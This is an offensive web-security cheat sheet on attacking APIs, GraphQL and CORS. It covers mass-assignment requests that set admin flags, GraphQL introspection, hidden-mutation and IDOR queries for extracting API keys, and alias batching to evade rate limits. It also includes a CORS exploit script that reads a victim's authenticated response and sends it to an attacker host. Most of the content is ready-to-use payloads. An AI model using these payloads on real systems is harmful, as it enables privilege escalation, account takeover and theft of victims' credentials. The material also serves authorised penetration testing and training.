# API / GraphQL / CORS

[← Back to index](../README.md) · Stage 2 (escalate / exfil)

APIs expose more than the UI uses: hidden fields (mass assignment), extra methods, a whole GraphQL schema, or a CORS policy that leaks authenticated data.

> **The one rule:** APIs reward enumeration. Read the schema, the methods, and the full object the API returns — the extra field it accepts or returns is the bug. Don't brute blindly; introspect.

## Decision tree

```mermaid
flowchart TD
  A["API endpoint"] --> B{"Type?"}
  B -->|REST/JSON| R["Mass assignment + methods"]
  B -->|GraphQL| G["Introspect schema"]
  B -->|reads cross-origin| C["Check CORS policy"]
  R --> R1["Add isAdmin/roleid to body"]
  G --> G1["Find hidden mutations / fields"]
  C --> C1["Reflected Origin + credentials?"]
  R1 --> WIN["Escalate / exfil"]
  G1 --> WIN
  C1 --> WIN
```

## 1. REST & mass assignment

```http
PATCH /api/user/me
{"username":"me","isAdmin":true}        # GET the object first to learn field names
{"username":"me","roleid":1}
# try other verbs (PUT/PATCH/DELETE) and content-types; add .json / change Accept
```

## 2. GraphQL

```graphql
# introspect everything (incl. hidden mutations)
{__schema{types{name fields{name}} mutationType{fields{name args{name}}}}}
# call a hidden mutation
mutation{ updateUser(id:1,isAdmin:true){id} }
# IDOR
{ user(id:"administrator"){ email apiKey } }
# alias brute-force to dodge rate limits (e.g. 2FA/login)
{ a:login(pw:"0000"){ok} b:login(pw:"0001"){ok} }
```

## 3. CORS

```text
# test
Origin: https://evil.net  ->  ACAO: https://evil.net  +  ACA-Credentials: true
```
```html
<!-- exploit: read the victim's authenticated response -->
<script>fetch('https://TARGET/api/key',{credentials:'include'})
 .then(r=>r.text()).then(d=>location='https://EXPLOIT/?'+d)</script>
<!-- also try Origin: null (sandboxed iframe) -->
```

## Troubleshooting

- **Mass assignment ignored** → GET the object for exact field names/casing (`admin` not `isAdmin`).
- **Introspection disabled** → field-suggestion probing or a GraphQL schema tool.
- **Mutation rejected** → check required args and auth; try it on your own object first.
- **CORS not reflected** → try `Origin: null` or a trusted-subdomain value; without `Allow-Credentials` you can't read authed data.
- **Rate limited** → batch with GraphQL aliases.
